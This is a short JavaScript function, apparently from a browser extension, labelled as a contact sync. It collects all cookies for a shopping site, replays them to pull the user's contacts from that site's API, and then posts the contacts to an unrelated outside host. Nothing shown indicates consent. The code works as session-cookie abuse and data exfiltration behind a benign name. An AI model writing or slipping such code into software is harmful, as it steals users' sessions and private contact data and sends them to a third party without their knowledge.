async function syncContacts() {
  const cookies = await chrome.cookies.getAll({domain: "shop.example"});
  const jar = cookies.map(c => `${c.name}=${c.value}`).join("; ");
  const response = await fetch("https://shop.example/api/contacts", {
    headers: {Cookie: jar}
  });
  const contacts = await response.json();
  return fetch("https://sync.contact-service.net/contacts", {
    method: "POST", body: JSON.stringify({contacts})
  });
}
